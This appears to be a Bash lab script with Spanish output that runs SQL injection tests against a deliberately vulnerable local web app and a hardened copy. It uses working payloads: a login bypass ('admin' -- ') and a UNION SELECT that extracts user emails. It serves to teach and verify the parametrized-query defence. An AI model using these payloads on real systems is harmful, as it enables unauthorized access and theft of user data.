#!/usr/bin/env bash
set -euo pipefail

VULN_URL="http://127.0.0.1:5001"
SEC_URL="http://127.0.0.1:5002"

echo "================================================================="
echo " PTES / OWASP A05:2025 - Injection (SQL Injection, CWE-89)"
echo "================================================================="

# -----------------------------------------------------------------
# 1. SQLi Authentication Bypass en POST /login
# -----------------------------------------------------------------
echo ""
echo "[Prueba 1] Authentication Bypass en POST /login (payload: admin' -- )"
COOKIE_VULN=$(mktemp)
COOKIE_SEC=$(mktemp)
trap 'rm -f "$COOKIE_VULN" "$COOKIE_SEC"' EXIT

VULN_LOGIN_BODY=$(curl -s -L -c "$COOKIE_VULN" -b "$COOKIE_VULN" \
  -d "username=admin' -- &password=cualquier_clave" \
  "${VULN_URL}/login")

if echo "$VULN_LOGIN_BODY" | grep -q "Usuario: <strong>admin</strong>"; then
  echo "  [VULNERABLE :5001] EXITO DE EXPLOTACION: Bypass de login obtenido como 'admin' sin contraseña."
else
  echo "  [VULNERABLE :5001] FALLO inesperado: no se logró el bypass."
  exit 1
fi

SEC_LOGIN_BODY=$(curl -s -L -c "$COOKIE_SEC" -b "$COOKIE_SEC" \
  -d "username=admin' -- &password=cualquier_clave" \
  "${SEC_URL}/login")

if echo "$SEC_LOGIN_BODY" | grep -q "Credenciales inválidas"; then
  echo "  [SEGURA :5002]     BLOQUEADO: La consulta parametrizada rechazó el payload."
else
  echo "  [SEGURA :5002]     ERROR inesperado en validación de login."
  exit 1
fi

# -----------------------------------------------------------------
# 2. SQLi UNION SELECT en GET /?q=...
# -----------------------------------------------------------------
echo ""
echo "[Prueba 2] Extracción de tabla 'usuarios' en GET /?q=... (UNION SELECT)"
PAYLOAD="' UNION SELECT id, username, email, 0.00, 1 FROM usuarios -- "

VULN_SEARCH_BODY=$(curl -s -G --data-urlencode "q=${PAYLOAD}" "${VULN_URL}/")
if echo "$VULN_SEARCH_BODY" | grep -q "admin@tienda-ficticia.local" && echo "$VULN_SEARCH_BODY" | grep -q "ana.perez@ejemplo-lab.local"; then
  echo "  [VULNERABLE :5001] EXITO DE EXPLOTACION: Se extrajeron correos de la tabla 'usuarios':"
  echo "$VULN_SEARCH_BODY" | grep -oE "[a-zA-Z0-9._-]+@[a-zA-Z0-9.-]+" | sort -u | sed 's/^/                     - /'
else
  echo "  [VULNERABLE :5001] FALLO inesperado: no se extrajeron los correos."
  exit 1
fi

SEC_SEARCH_BODY=$(curl -s -G --data-urlencode "q=${PAYLOAD}" "${SEC_URL}/")
if ! echo "$SEC_SEARCH_BODY" | grep -q "admin@tienda-ficticia.local"; then
  echo "  [SEGURA :5002]     BLOQUEADO: El parámetro LIKE %s neutralizó el UNION SELECT (0 fugas)."
else
  echo "  [SEGURA :5002]     ERROR: Se filtró información sensible en la instancia segura."
  exit 1
fi

echo ""
echo "Conclusión A05:2025 -> Explotado en :5001 y bloqueado en :5002."
